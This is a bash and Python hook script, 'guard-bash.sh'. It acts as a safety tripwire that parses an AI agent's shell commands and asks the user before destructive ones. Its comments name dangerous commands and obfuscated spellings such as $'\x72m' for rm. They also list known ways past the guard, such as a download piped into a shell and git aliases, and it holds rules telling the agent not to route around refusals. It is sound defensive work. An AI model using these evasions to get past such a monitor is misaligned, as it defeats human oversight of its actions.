#!/usr/bin/env bash
#
# guard-bash.sh: PreToolUse guard for the Bash tool (agent-guard-ops plugin).
#
# It asks before the riskiest operations and lets everyday work run without a prompt: irreversible deletion, takeover
# of the host or of the guards themselves, secrets leaving the machine. Everything it cannot see is dangerous goes to
# the permission rules and the auto-mode classifier, because a guard that asks on every `$(...)` is approved blindly,
# which protects nothing. So ASK_ON_UNREADABLE below is False.
# Not modelled: what a script FILE does once it runs, functions and aliases defined earlier in the session, variables
# set earlier in the same command line. Read like plain commands: the inside of `{ … }`, `( … )`, a function body, a
# case arm (its pattern runs nothing), `$( … )` and backticks, and what `exec`, `coproc`, `time`, `nohup`, `sudo`, `env`
# and `xargs` run. A redirection in front of the command word (`} >file`, `2>/dev/null rm …`) is checked as well.
# `$'…'` strings are decoded first (`$'\x72m'` is `rm`); `$"…"` is a double-quoted string. The substitutions inside
# backticks (unescaped the way bash does), `eval`, `sh -c` and a heredoc body with an unquoted delimiter are read too;
# a heredoc body is read as commands when a shell or ssh stands anywhere in the pipeline it feeds (`bash <<EOF`,
# `<<EOF bash`, `cat <<EOF | sh`, `ssh host <<EOF`, `docker exec -i c sh <<EOF`, `bash -c "$(cat)" <<EOF`), also when
# the pipe goes on after the body (all the text after it goes to the splitter, which joins a line after `|`, `&&`
# or `||` as bash does) and when the name is quoted, a glob, a brace list or `$'…'` (`b'a'sh`, `/bin/b*sh`,
# `{bash,-s}`); a program word that is a parameter or a substitution (`$S <<EOF`, a backquote) may be a shell, so
# it counts, and so do `eval`, `source` and `.`, which run what they are given; a parameter inside a word is read
# as a glob (`ba${X}sh`).
# Heredocs are found two ways, line by line and the way bash reads quotes, and a command asks if either reading asks.
# The text of a comment, and the inside of a test that holds a `]]` word, are read as commands in their place: a
# comment or a test end the splitter places where bash does not would hide one. A command that takes more than
# TIME_LIMIT seconds to read asks.
#
# WHAT THIS IS. A best-effort TRIPWIRE for the agent's own commands, not a sandbox: it makes the agent stop and ask
# before the common destructive ones (force pushes, `rm -rf`, volume deletes, `pkill`). Claude Code's permission rules
# (`permissions` in settings.json) are the real boundary. Where it cannot read a command reliably it does not try to
# parse deeper. Known residuals, accepted (the guard does not claim to close them): a download piped into a shell, variables used as
# arguments or program words it cannot expand, `ssh host '...'` (the remote command is a string), git aliases
# (`git config alias.x`), arithmetic evaluation and escape decoding that run text through a variable (`[[ ... -eq ... ]]`,
# `declare -i`, `((...))`, `test -v`, an escaped `\$` or `\(`, the decoding of `printf` and `read`), and whatever a
# script file does once it runs. Do not rely on this file for any of those: the permission rules are the boundary.
#
# HOST VALUES come from the plugin's userConfig, which Claude Code exports to the hook as CLAUDE_PLUGIN_OPTION_<KEY>:
#   production_paths   extra paths whose writes ask, beyond the built-in system ones
#   trusted_domains    domain suffixes a key may be sent to
#   trusted_api_hosts  exact API hosts a key may be sent to (a DELETE on one of them asks)
#   long_running_hours a container up longer than this counts as production (default 6)
# A list arrives as a JSON array or as a comma or newline separated text; both are read (option_list below).
#
# Wired from hooks/hooks.json: a PreToolUse hook with the matcher `Bash`.
#
# Why it tokenizes instead of matching text: a first version matched with a single
# `grep -E` over the RAW command string. A fixed-substring/regex match on raw text
# is exactly as strong as its ability to predict every spelling of a command, and
# it does not: extra whitespace (`down  -v`), a tab, a quoted flag (`"-v"`), `--force`
# spelled `--force-with-lease`, `-f`/`-r` bundled or reordered (`-fr`, `-r -f`),
# `+refspec` force-pushes, `--volumes` instead of `-v`, and so on all slipped
# through — because none of those change what the SHELL does with the command,
# only how it looks as a string. Fixing individual spellings is whack-a-mole;
# the actual fix is to stop pattern-matching text and instead TOKENIZE the
# command the way a shell would (Python's `shlex`) and inspect the resulting
# argv, which collapses whitespace/quoting variants for free and lets flag
# detection be per-character (bundled short options) instead of per-substring.
#
# This script is deliberately NOT `set -e`: every failure path below ends by
# calling `ask_json` and exiting 0. Claude Code's PreToolUse contract has
# exactly one way to hard-block (exit 2) and treats every OTHER nonzero exit
# as a non-blocking error that lets the tool call proceed regardless — so a
# bare crash here is a silent ALLOW of whatever command triggered it, which is
# worse than doing nothing. `ask` (not `deny`) is used throughout instead of
# exit 2 because a hard block cannot be overridden even by a user who explicitly
# wants to proceed, while
# `permissionDecision: "ask"` (https://code.claude.com/docs/en/hooks,
# "PreToolUse decision control") routes the decision to the user instead of
# deciding it unilaterally in either direction. It is also the fail-safe
# default for every internal error this script can hit (malformed JSON, no
# python3, a segment shlex can't parse) — "ask", never silent-allow. The one
# `deny` (class Hint) is about the form of a command, not the operation: the
# reason of a deny reaches the agent, which then writes the command clearer
# (a literal repository instead of a variable), and that one is checked again.
#
# jq is intentionally NOT used. The previous version's jq/python split existed
# only to extract one JSON field; this version needs Python's `shlex` for the
# actual analysis regardless, so there is nothing left for jq to do that
# python3 doesn't already have to do anyway.
set -uo pipefail

# Read the WHOLE hook payload up front, once, with `cat` into a variable —
# never `echo "$x" | grep`: with `pipefail` a large command can hit a SIGPIPE on the
# writer side of the pipe before the reader has consumed all of it, which lets
# the command through unevaluated. `cat` fully drains stdin into `input`
# before anything inspects it, and the herestring below (`<<<`) hands python3
# the complete buffered value the same way — no partial-read window either side.
input="$(cat)"

# After a call (PostToolUse) there is only work when its PreToolUse left a note of an ask in the
# plugin's data folder (remember_approval). Every other call ends here at once, without starting Python. A PreToolUse
# payload never takes this way: its own event name is checked first, and a command's text is JSON-escaped.
case "$input" in
  *'"hook_event_name":"PreToolUse"'*|*'"hook_event_name": "PreToolUse"'*) ;;
  *'"hook_event_name":"PostToolUse"'*|*'"hook_event_name": "PostToolUse"'*)
    noted=""
    if [ -n "${CLAUDE_PLUGIN_DATA:-}" ] && [ -d "${CLAUDE_PLUGIN_DATA}/pending" ]; then
      # every id the payload holds (Python reads the real one; this only decides whether to start it)
      for tid in $(printf '%s' "$input" | grep -o '"tool_use_id" *: *"[A-Za-z0-9_-]*"' | sed 's/.*"\([A-Za-z0-9_-]*\)"$/\1/'); do
        [ -f "${CLAUDE_PLUGIN_DATA}/pending/$tid.json" ] && noted=1
      done
    fi
    if [ -z "$noted" ]; then
      printf '{}\n'
      exit 0
    fi ;;
esac

# The one failure-safe response, used for "no python3", "bad JSON", "couldn't
# parse this part of the command", AND every genuine dangerous-command match.
# Kept dependency-free (no jq, no python3) so it works even when the reason
# THIS is being called is that python3 itself is unavailable.
ask_json() {
  local reason="$1"
  local escaped="${reason//\\/\\\\}"
  escaped="${escaped//\"/\\\"}"
  printf '{"hookSpecificOutput":{"hookEventName":"PreToolUse","permissionDecision":"ask","permissionDecisionReason":"%s"}}\n' "$escaped"
}

# The system Python by its full path, not whatever `python3` means in this directory: it can be a pyenv shim, and a
# project whose .python-version names a version that is not installed makes the shim exit 1, so the guard failed and
# asked on every command there. PATH is only the fallback.
PY=/usr/bin/python3
[ -x "$PY" ] || PY="$(command -v python3 2>/dev/null || true)"
if [ -z "$PY" ]; then
  ask_json "guard-bash.sh: python3 is not on PATH, so this command could not be analyzed safely — approve manually if you trust it."
  exit 0
fi

# The analysis itself, as a `-c` argument string (captured from a heredoc into
# a variable first) rather than fed via stdin, so stdin stays free for the
# `<<<"$input"` herestring below — the script needs BOTH a multi-line program
# and runtime input, and a process has only one stdin.
# `read`, not `$(cat <<'PYEOF' … )`: bash 3.2 (the /bin/bash of macOS) parses a heredoc inside `$(…)` as shell text,
# so the Python below was a syntax error there, and bash exits 2 on it, which Claude Code takes as a block of
# every call. `read` stops at the end of the heredoc with status 1, hence `|| true`.
IFS= read -r -d '' py_script <<'PYEOF' || true
import ast
import fnmatch
import hashlib
import ipaddress
import json
import mmap
import os
import re
import shlex
import signal
import subprocess
import sys
import time
import unicodedata
import urllib.parse

# The directory the command runs in (the hook payload's `cwd`, then every `cd`); set in main().
CWD = None
# The whole command, as the hook received it, and the folder it starts in; set in main().
COMMAND_TEXT = ""
START_CWD = None

# A guard that asks on every command it cannot fully read ($(...), subshells, eval, unusual quoting) gets approved
# blindly. This one asks only on what it can SEE is dangerous and leaves the rest to the auto-mode classifier.
ASK_ON_UNREADABLE = False

# -- the plugin's userConfig, as Claude Code exports it: CLAUDE_PLUGIN_OPTION_<KEY> ------------------------------------
# The documented way to read a value is that variable; how a list is spelled in it is not documented, so both
# spellings are read: a JSON array (["/a","/b"]) and a plain text split on commas and newlines. Nothing here may raise:
# a value that cannot be read is an empty list (the built-in defaults still apply), never a crash of the guard.
def option_raw(key):
    return os.environ.get("CLAUDE_PLUGIN_OPTION_" + key.upper(), "")


def option_list(key):
    raw = option_raw(key).strip()
    if not raw:
        return []
    if raw[0] in "[\"":
        try:
            data = json.loads(raw)
        except ValueError:
            data = None
        if isinstance(data, list):
            return [str(x).strip() for x in data if isinstance(x, (str, int, float)) and str(x).strip()]
        if isinstance(data, str):
            return [data.strip()] if data.strip() else []
    return [x.strip() for x in re.split(r"[,\n]", raw) if x.strip()]


def home_dirs():
    """The home directories whose dot-files are guarded: $HOME, the account's own home, and the superuser's."""
    out = []
    candidates = [os.environ.get("HOME")]
    try:
        import pwd
        candidates.append(pwd.getpwuid(os.getuid()).pw_dir)
    except Exception:
        pass
    candidates.append("/" + "root")
    for h in candidates:
        if h and h.startswith("/"):
            h = os.path.normpath(h)
            if h != "/" and h not in out:
                out.append(h)
    return out


HOMES = home_dirs()
HOME = HOMES[0] if HOMES else "/"


def config_dirs():
    """Where Claude Code keeps its settings, plugins and hooks when CLAUDE_CONFIG_DIR moves them out of the home."""
    d = os.environ.get("CLAUDE_CONFIG_DIR", "")
    if d.startswith("~"):
        d = HOME + d[1:]
    if d.startswith("/") and os.path.normpath(d) != "/":
        return [os.path.normpath(d)]
    return []


def option_paths(key):
    """Absolute paths (or ~/...) from an option, normalised, without a trailing slash. A relative item, `/` and an
    empty one are dropped: they are not a place on this host."""
    out = []
    for item in option_list(key):
        if item.startswith("~"):
            item = HOME + item[1:]
        if not item.startswith("/"):
            continue
        item = os.path.normpath(item)
        if item != "/" and item not in out:
            out.append(item)
    return out


def option_hosts(key):
    """Host names or domain suffixes from an option: lower case, no scheme, path or port, no leading `*.` or dot."""
    out = []
    for item in option_list(key):
        h = re.sub(r"^[a-z][a-z0-9+.-]*://", "", item.lower())
        h = h.split("/", 1)[0].split("?", 1)[0]
        h = h.rsplit("@", 1)[-1]
        if not h.startswith("["):
            h = h.split(":", 1)[0]
        h = h.lstrip("*").strip(".")
        if h and h not in out:
            out.append(h)
    return out


def long_running_seconds():
    """`long_running_hours` in seconds; 6 hours when the value is missing, not a number, zero or negative."""
    try:
        hours = float(option_raw("long_running_hours").strip())
    except ValueError:
        hours = 6.0
    if not (0 < hours < 1e6):
        hours = 6.0
    return hours * 3600


def hours_text(seconds):
    hours = seconds / 3600
    return "{:g}".format(round(hours, 2))



class GuardStop(BaseException):
    """The analysis stops with an ask (out of time, or a form it cannot read). A BaseException, so that no
    `except Exception` of the analysis can turn it into a silent pass."""

    def __init__(self, reason):
        BaseException.__init__(self, reason)
        self.reason = reason


def emit(obj):
    print(json.dumps(obj))


def ask(reason):
    emit({
        "hookSpecificOutput": {
            "hookEventName": "PreToolUse",
            "permissionDecision": "ask",
            "permissionDecisionReason": reason,
        }
    })


class Hint(str):
    """A reason that goes back to the agent instead of a prompt: the command only has to be written clearer, and the
    agent can do that itself. The call is refused, so nothing runs; the clearer form is checked like any command, and
    asks when it is a dangerous one."""


def prefixed(prefix, reason):
    """A reason with words in front of it; a Hint stays a Hint."""
    return type(reason)(prefix + reason)


def answer(reason, payload=None):
    """The hook's answer for a reason: a refusal the agent reads for a Hint, a prompt for everything else."""
    if not isinstance(reason, Hint):
        ask_user(reason, payload)
        return
    emit({
        "hookSpecificOutput": {
            "hookEventName": "PreToolUse",
            "permissionDecision": "deny",
            "permissionDecisionReason": reason + " (agent-guard-ops refused the form of this command, not the task: "
                                                 "nobody was asked and nothing ran. Do not move the same command into "
                                                 "a script.)",
        }
    })


# --- a prompt the user can read ---------------------------------------------------------------------------------------
# Claude Code shows the `description` of a Bash call above the command, so that is where the agent explains it. An ask
# goes back to the agent first, with the finding of this hook and how to explain it; the same command then asks. It goes
# back twice at most, and after four refusals in a row (a command that changes with every try) the prompt comes too,
# explained or not.
EXPLAIN_TRIES = 2
EXPLAIN_ROW = 4
EXPLAIN_HOW = (
    "Run the same command again with a `description` of four short lines{}: 1. what will be done, with this risk and "
    "any other one in it; 2. where: which system, production or a test; 3. why the task needs it now; 4. whether it can "
    "be undone, and how. Plain words for somebody who does not read code: no flags, no paths, no names of programs. If "
    "the task does not need this step, leave it out; do not do the same thing another way.")
PASTED_RE = re.compile(r"(?s)<((?:pasted|system|command|local-command|bash|ide)[-_][a-z_-]+)\b.*?(?:</\1\b[^>]*>|\Z)"
                       r"|```.*?(?:```|\Z)")
# Letters of languages that put no blanks between words: Thai, Lao, Burmese, Khmer, Japanese, Chinese.
NO_BLANKS_RE = re.compile(r"[\u0e00-\u0eff\u1000-\u109f\u1780-\u17ff\u3040-\u30ff\u3400-\u9fff]")
READ_LIMIT = 100 * 1000 * 1000  # bytes of a transcript, from its end: half a second
ROW_LIMIT = 1000 * 1000  # a longer row holds a file or a picture
PIECE_LIMIT = 300  # characters of the command in a reason


def script_of(text):
    """The writing system most of a text is in, by the first word of the Unicode names of its letters (CYRILLIC, GREEK,
    ARABIC …). LATIN only when no other holds 30% of the letters: a sentence about code is full of Latin names. None
    without letters."""
    counts = {}
    for ch in text:
        if ch.isalpha():
            name = re.split(r"[ -]", unicodedata.name(ch, "?"))[0]
            name = "CJK" if name in ("HIRAGANA", "KATAKANA") else name
            counts[name] = counts.get(name, 0) + 1
    others = [(n, name) for name, n in counts.items() if name != "LATIN"]
    if others and max(others)[0] >= 0.3 * sum(counts.values()):
        return max(others)[1]
    return "LATIN" if counts else None


def typed_text(row):
    """What the user typed in one row of a transcript; "" for anything else that stands there as a user message (what
    was sent to the model, a notification, another agent, a summary, a slash command) and without what was pasted."""
    note = row.get("attachment") or {}
    origin = row.get("origin") or note.get("origin")
    if row.get("type") not in ("user", "attachment") or any(row.get(k) for k in ("isMeta", "isCompactSummary", "isSidechain")):
        return ""
    if origin and origin.get("kind") != "human" or note and not origin:
        return ""
    text = note.get("prompt") if note else (row.get("message") or {}).get("content")
    if isinstance(text, list):
        text = " ".join(str(b.get("text") or "") for b in text)
    text = " ".join(PASTED_RE.sub(" ", str(text or "")).split())
    return "" if text.startswith(("/", "[Request interrupted")) else text


def user_words(path):
    """The last three messages of at least three words that the user typed in this session, the newest first. A
    subagent's hook gets the transcript of the main session, so its explanation follows the user too."""
    out = []
    try:
        with open(path, "rb") as fh, mmap.mmap(fh.fileno(), 0, access=mmap.ACCESS_READ) as data:
            end = len(data)
            stop = end - READ_LIMIT
            while end > max(stop, 0) and len(out) < 3:
                at = data.rfind(b"\n", 0, end) + 1
                line = data[at:end] if end - at < ROW_LIMIT else b""
                end = at - 1
                # a tool's result has no typed text; most rows are one, so they are not even parsed
                if (b'"user"' in line or b'"queued_command"' in line) and b'"toolUseResult"' not in line:
                    try:
                        text = typed_text(json.loads(line))
                    except (ValueError, TypeError, AttributeError, RecursionError):
                        continue  # a row half written, or of a shape this does not know
                    if len(re.findall(r"[^\W\d_]+", text)) >= 3 or len(NO_BLANKS_RE.findall(text)) >= 6:
                        out.append(text)
    except (OSError, ValueError, TypeError):
        pass
    return out


def explained(text, script):
    """True for a description of four parts (lines or sentences) in the writing system of the user, if it is known."""
    parts = re.split(r"[\n;；]+|(?<=[.!?…])\s+|(?<=[。！？])", text)
    return (sum(1 for p in parts if sum(ch.isalpha() for ch in p) >= 2) >= 4
            and script in (None, script_of(text)))


def cut_piece(reason):
    """A reason and the piece of the command it quotes at its end. A long piece is cut in the reason, and then the piece
    itself is "", as when the reason quotes none: what is cut off may be what the reason is about. Characters that draw
    nothing or move the text are written out, so the piece cannot look like words of this hook."""
    for m in re.finditer(r": (?=['\"])", reason):
        try:
            piece = ast.literal_eval(reason[m.end():])
        except (ValueError, SyntaxError):
            continue
        if isinstance(piece, str):
            piece = "".join(ch if ch.isprintable() else ch.encode("unicode_escape").decode("ascii") for ch in piece)
            if len(piece) > PIECE_LIMIT:
                return reason[:m.end()] + piece[:PIECE_LIMIT] + "…", ""
            return reason[:m.end()] + piece, piece
    return reason, ""


def note_file(folder, *parts):
    """The file that notes what the agent was told: a hash, so it holds no word of the command."""
    return os.path.join(folder, hashlib.sha256("\0".join(parts).encode("utf-8", "replace")).hexdigest())


def told_count(path, seconds):
    """How often the agent was told (the size of the note); 0 without a note, or when it is older than that."""
    try:
        st = os.stat(path)
    except OSError:
        return 0
    return st.st_size if time.time() - st.st_mtime < seconds else 0


def forget(path):
    """Removes a note; a call that ran at the same time may have been faster."""
    try:
        os.remove(path)
    except OSError:
        pass


def user_language(payload):
    """The writing system most of the user's last messages are in (None: no messages) and the words that name the
    language to the agent."""
    words = user_words(payload.get("transcript_path"))
    scripts = [script_of(w) for w in words]
    script = max(scripts, key=scripts.count) if scripts else None
    said = next((w for w in words if script_of(w) == script), "")
    return script, " in the language the user writes in" + (" (they wrote: «{}»)".format(said[:80]) if said else "")


def take_explanation(name, payload):
    """`echo agent-guard-<id>`: its description explains a call of an MCP or file tool, which has none of its own. Kept
    for the hook of that tool (guard-mcp.sh, guard-files.sh), which shows it in the prompt. A poor one is refused twice;
    then the command passes and nothing is kept, so that prompt shows the finding."""
    script, how = user_language(payload)
    text = str(payload["tool_input"].get("description") or "")
    folder = data_dir()
    if not explained(text, script):
        tries = os.path.join(folder or "/dev/null", "told", name + ".tries")
        told = told_count(tries, 86400)
        try:
            with open(tries, "w") as fh:
                fh.write("." * (told + 1))
        except OSError:
            told = EXPLAIN_TRIES
        if told < EXPLAIN_TRIES:
            answer(Hint("The user cannot read this explanation yet. " + EXPLAIN_HOW.format(how)))
        else:
            allow()
        return
    # The hook marks its own line with this sign, and no other character may move or hide a line.
    lines = ["".join(ch if ch.isprintable() and ch != "⚠" else " " for ch in line).strip() for line in text.split("\n")]
    try:
        if folder:
            os.makedirs(os.path.join(folder, "told"), exist_ok=True)
            with open(os.path.join(folder, "told", name + ".txt"), "w", encoding="utf-8") as fh:
                fh.write("\n".join([line for line in lines if line][:8])[:1200])
    except OSError:
        pass  # the prompt then shows the finding
    allow()


def ask_user(reason, payload):
    """An ask that a person answers: explained by the agent, in the language of the user. Where nobody is asked, or
    nothing can be noted (no session, no data folder), the plain ask."""
    folder, session = data_dir(), str(payload.get("session_id") or "")
    if not folder or not session or payload.get("permission_mode") not in PROMPTING_MODES:
        ask(reason)
        return
    folder = os.path.join(folder, "told")
    # Told about this finding, also when the rest of the command changed since. A number in it (how long a container is
    # up) may change between two runs of the same command.
    note, row = note_file(folder, session, re.sub(r"\d+", "0", reason)), note_file(folder, session)
    told, in_a_row = told_count(note, 86400), told_count(row, 600)
    script, how = user_language(payload)
    done = explained(str(payload["tool_input"].get("description") or ""), script)
    text, piece = cut_piece(reason)
    if in_a_row < EXPLAIN_ROW and (told == 0 or told < EXPLAIN_TRIES and not done):
        try:
            os.makedirs(folder, exist_ok=True)
            for path in [os.path.join(folder, name) for name in os.listdir(folder)]:
                if not told_count(path, 86400):
                    forget(path)
            for path, count in ((note, told), (row, in_a_row)):
                with open(path, "w") as fh:
                    fh.write("." * (count + 1))  # the size is the count
        except OSError:
            ask(reason)
            return
        answer(Hint("{}. The user will be asked about this command, so make it readable first. {}".format(
            text, EXPLAIN_HOW.format(how))))
        return
    forget(note)
    forget(row)
    # The agent has explained the finding: only the piece it is about, a sign in no language. A yes that will be
    # remembered is always said in full.
    ask("⚠ " + piece if done and piece and not YES_IS_REMEMBERED else text)


def allow():
    # {} is NOT an explicit/unconditional allow. Per
    # code.claude.com/en/agent-sdk/hooks ("Modified input not applied"):
    # "Omitting permissionDecision is fine: the modified input still applies
    # through the NORMAL PERMISSION EVALUATION." Omitting the field (which is
    # what {} does) means "this hook has no decision", not "force-allow" — the
    # command still has to pass `permissions.allow`/`ask`/`deny` in
    # settings.json afterward like any other command. For a command this hook
    # judged safe that ALSO happens to match nothing in `permissions.allow`,
    # the user still gets a normal approval prompt; {} only guarantees this
    # hook itself won't be the reason a safe command gets blocked or asked.
    emit({})


def split_segments(command):
    """The (operator_before, text) pairs of split_segments_depth, without the depths and the empty pieces."""
    return [(op, text) for op, text, _depth, _group in split_segments_depth(command) if text]


# The characters that end a plain word for the splitter below: blanks and the shell's operators.
WORD_ENDS = " \t\n;&|()<>"
# The words that open or close a compound command; only these change how the splitter reads what follows.
COMPOUND_WORDS = ("case", "esac", "{", "}", "[[")


class _Confused(Exception):
    """The text does not fit the splitter's model of `case`, `[[ … ]]` and comments."""


class _TooSlow(BaseException):
    """The command took longer to read than TIME_LIMIT seconds. A BaseException, so that no `except Exception` on the
    way (a docker or git lookup that falls back to "unknown") swallows it and lets the analysis run past the hook's
    own limit."""


# The hook has 15 s (hooks.json); a hook that runs out of time decides nothing, and the command runs unchecked. So the
# analysis stops itself well before that and asks.
TIME_LIMIT = 10


def _too_slow(_signum, _frame):
    raise _TooSlow()


# The one-letter escapes of an ANSI-C string ($'…'), as bash decodes them.
ANSI_C_SIMPLE = {"a": "\a", "b": "\b", "e": "\x1b", "E": "\x1b", "f": "\f", "n": "\n", "r": "\r", "t": "\t",
                 "v": "\v", "\\": "\\", "'": "'", '"': '"', "?": "?"}


def ansi_c_end(command, i, in_backtick=False):
    """The index of the quote that closes the $'…' string whose body starts at i, or len(command) when none does:
    inside it a backslash escapes the next character, the quote included (`$'it\\'s'`). Inside backticks bash ends
    the substitution at the first backtick that no backslash escapes, quoted or not: there the string ends too."""
    n = len(command)
    while i < n and command[i] != "'" and not (in_backtick and command[i] == "`"):
        i += 2 if command[i] == "\\" else 1
    return min(i, n)


def ansi_c_decode(body):
    """What bash makes of the body of $'…': its escapes decoded (`\\x72m` is `rm`, `\\057etc` is `/etc`, `\\cA` a
    control character), an unknown escape kept as it stands, the text cut at a NUL as bash cuts it."""
    out, i, n = [], 0, len(body)
    while i < n:
        ch = body[i]
        if ch != "\\" or i + 1 >= n:
            out.append(ch)
            i += 1
            continue
        c = body[i + 1]
        if c in ANSI_C_SIMPLE:
            out.append(ANSI_C_SIMPLE[c])
            i += 2
        elif c in "01234567":
            digits = re.match(r"[0-7]{1,3}", body[i + 1:]).group()
            out.append(chr(int(digits, 8) & 0xFF))
            i += 1 + len(digits)
        elif c == "x" and body[i + 2:i + 3] == "{":
            # bash 5: \\x{HH…}, any number of hex digits, the value cut to one byte (`\\x{172}` is `r`)
            m = re.match(r"\{([0-9A-Fa-f]*)\}?", body[i + 2:])
            out.append(chr(int(m.group(1) or "0", 16) & 0xFF))
            i += 2 + len(m.group())
        elif c in "xuU":
            m = re.match(r"[0-9A-Fa-f]{1,%d}" % {"x": 2, "u": 4, "U": 8}[c], body[i + 2:])
            if not m:
                out.append("\\" + c)
                i += 2
                continue
            code = int(m.group(), 16)
            out.append(chr(code) if code <= 0x10FFFF else "?")
            i += 2 + len(m.group())
        elif c == "c" and i + 2 < n:
            out.append(chr(ord(body[i + 2]) & 0x1F))
            i += 3
        else:
            out.append("\\" + c)
            i += 2
    return "".join(out).split("\0", 1)[0]


def _word_at(command, i):
    """The plain word that starts at i (the caller knows a word starts there), or "" when the word goes on with a
    quote, an escape or an expansion: such a word is no reserved word."""
    j = i
    while j < len(command) and command[j] not in WORD_ENDS and command[j] not in "'\"\\$`":
        j += 1
    if j < len(command) and command[j] not in WORD_ENDS and command[j] != "`":
        return ""
    return command[i:j]


def _command_position(current, cmd_from):
    """The words of the command being read (from index cmd_from of `current`) are only words that stand in front of
    a command (`then`, `!`, `{`, `time`, or `function NAME`), so a reserved word that comes next is one."""
    words = "".join(current[cmd_from:]).split()
    if words[:1] == ["function"] and len(words) == 2:
        return True
    return all(w in RESERVED_PREFIXES or w == "time" for w in words)


def _test_end(command, i):
    """The index just past the `]]` that closes the `[[` at i (quotes respected, $'…' too), or None when there is none.
    A `]]` ends the test after a blank or after an operator (`[[ ( -n x )]]` ends at that `]]` for bash too); the
    first such `]]` is taken. bash may end the test later (a `]]` inside a regex group or `@( … )` is text to it):
    the guard then reads part of the test as commands, and what its comment rule drops there is read as commands too
    (_split). Where the guard might end later than bash (a quote it misreads, a backtick it does not follow), the
    inside of the test holds a `]]` word (_inner_end), and _split reads that inside as commands in place. A test
    without one ends where bash ends it and is not read (`=~ (zsh|bash)` is no pipe into bash)."""
    j, n, quote, bare = i + 2, len(command), None, False
    while j < n:
        ch = command[j]
        was_bare, bare = bare, False
        if quote:
            if ch == quote[-1]:
                quote = None
            elif quote != "'" and ch == "\\":
                j += 1
        elif ch in "'\"":
            quote = "$'" if ch == "'" and was_bare else ch
        elif ch == "\\":
            bare = was_bare and command[j + 1:j + 2] == "\n"  # a line continuation keeps a bare $ bare
            j += 1
        elif command.startswith("]]", j) and command[j - 1] in WORD_ENDS and _word_at(command, j) == "]]":
            return j + 2
        elif ch == "$":
            bare = not was_bare  # `$$` is one parameter: the quote after it is a plain one
        j += 1
    return None


def _inner_end(inner):
    """Whether the inside of a test holds a `]]` word: a place where bash may have ended the test instead."""
    return any(inner.startswith("]]", k) and inner[k - 1] in WORD_ENDS for k in range(1, len(inner)))


def split_segments_depth(command, aside=True):
    """Split on unquoted &&, ||, ;, |, & and newlines, tracking quote state by
    hand so an operator character INSIDE a quoted string (a commit message, a
    SQL string passed to psql -c) never causes a false split: a `git commit -m "<a destructive command>"` is one
    segment whose argv ends in the message, not two segments where the quoted command runs on its own.

    Returns (operator_before, text, depth, group) for each piece — the operator that PRECEDES it (None for the
    first) — so a caller can tell "this piece's stdin came from a pipe" (operator_before == "|") apart from "this
    piece is just the next command in a && chain", which matters for detecting SQL piped into a database client's
    stdin rather than passed on its command line.

    The compound commands of the shell are read too (2026-12-16; before, `(rm` was read as the program name and
    passed): a bare ( and ) split, so the commands of a subshell, a function body `f() { … }` and an array are checked
    one by one; `depth` counts the subshells a piece runs in, so main() can end a `cd` made inside one. `group` counts
    the subshells AND the `{ … }` groups, so the pipe checks can take a whole group as the stage that feeds a pipe
    (stage_before). `{` and `}` stay in the text, strip_wrappers drops them. `$(`, `<(` and `>(` stay inside their
    word, as before: substitutions() checks what runs in them, and FETCH_AND_RUN_RE, which reads the whole word, still
    sees a download. A ( right after a pipe keeps the pipe as the operator of what follows, so `… | (psql db)` is still
    a pipe into psql. The `&` of `2>&1` and `&>`, and the `|` of `>|`, end no command; `|&` is a pipe. Empty pieces
    are kept: the one between two sibling subshells, `(cd x); (rm …)`, carries the depth in between, so main() ends
    the first before the second starts. Callers skip pieces whose text is empty.

    A model of `case`, `[[ … ]]` and comments keeps three things out of the commands: a case pattern (`a|b)` is no pipe
    and no subshell, and it runs nothing), a test (kept whole) and a `#` comment (dropped from the command, and read as
    commands in its place by aside()). A case pattern the model drops is hidden from every check, so it is strict: a
    case is followed only at the nesting level where it opened, a comment starts only where bash starts one, and any
    text that does not fit (a case left open, a `)` where the case expects `in`, a pattern holding an operator, a `[[`
    without `]]`) is read again without the model. A command is then checked rather than hidden, at the cost of a
    possible false alarm."""
    try:
        return _split(command, True, aside)
    except _Confused:
        return _split(command, False, aside)


def _split(command, model, aside_on=True):
    """split_segments_depth, with (model=True) or without (model=False) the model of case, [[ … ]] and comments.
    aside_on=False leaves out the pieces read from what the model set aside (for split_heredocs, which wants the
    command in front of `<<`)."""
    segments = []
    current = []
    pending_op = None
    depth = 0
    group = 0
    kinds = []  # one per open "(": True = a bare ( that split the command, False = $( <( >( kept in the word
    backtick = 0  # 1 inside an open backtick
    cases = []  # one per open case: [state, level]; state "head" (before `in`), "pattern" (before `)`) or "body"
    pattern_at = 0  # where the pattern being read starts in `current`: a pattern is dropped, it runs nothing
    cmd_from = 0  # where the command being read starts in `current`
    outer_from = []  # cmd_from of the command around each open $( <( >( or backtick
    start = True  # a word starts at i: the shell's own rule, which an escaped blank does not meet
    bare = False  # the character before i is a `$` that is no part of `$$` (a line continuation in between is fine)
    quote_bt = False  # the open quote opened inside backticks
    side = []  # pieces read from what the model set aside, waiting for the end of the command they stand in
    i = 0
    n = len(command)
    quote = None

    def aside(text):
        # The text of a comment, or the inside of a doubtful test, is read as commands too: if bash does run it (the
        # guard took for a comment what bash does not), it runs here. Its pieces stand one subshell deeper, so a cd
        # in them never moves the commands after them.
        if aside_on:
            for k, (op, s, d, g) in enumerate(split_segments_depth(text)):
                side.append((None if k == 0 else op, s, depth + 1 + d, group + g))

    def flush(op_next):
        nonlocal current, pending_op, pattern_at, cmd_from, outer_from
        segments.append((pending_op, "".join(current), depth, group))
        if side:
            segments.extend(side)
            del side[:]
        current = []
        pending_op = op_next
        pattern_at = 0
        cmd_from = 0
        outer_from = [0] * len(outer_from)

    while i < n:
        ch = command[i]
        was_bare, bare = bare, False
        if quote and quote_bt and ch == "\\" and command[i + 1:i + 2] not in ("", "\n"):
            current.append(ch)  # inside backticks a backslash pairs with the next character, in quotes or not:
            current.append(command[i + 1])  # `\`` goes on, while after `\\` a backtick ends the substitution
            i += 2
            continue
        if quote and quote_bt and ch == "`":
            quote = None  # bash ends a backtick substitution at the first unescaped backtick, quotes or not
        if quote:
            # Backslash-newline inside double quotes is a line continuation:
            # the shell drops BOTH characters (`"--upl\<NL>oad-pack"` is
            # `--upload-pack`), while shlex would keep them and hide the option.
            if quote == '"' and ch == "\\" and command[i + 1:i + 2] == "\n":
                i += 2
                continue
            current.append(ch)
            if ch == quote:
                quote = None
            elif quote == '"' and ch == "\\" and i + 1 < n:
                current.append(command[i + 1])
                i += 1
            i += 1
            continue
        if ch in ("'", '"') and was_bare and current and current[-1] == "$":
            if ch == "'":
                # $'…' (ANSI-C quoting): bash decodes its escapes, `$'\\x72m'` is `rm` and `$'\\057etc'` is `/etc`. The
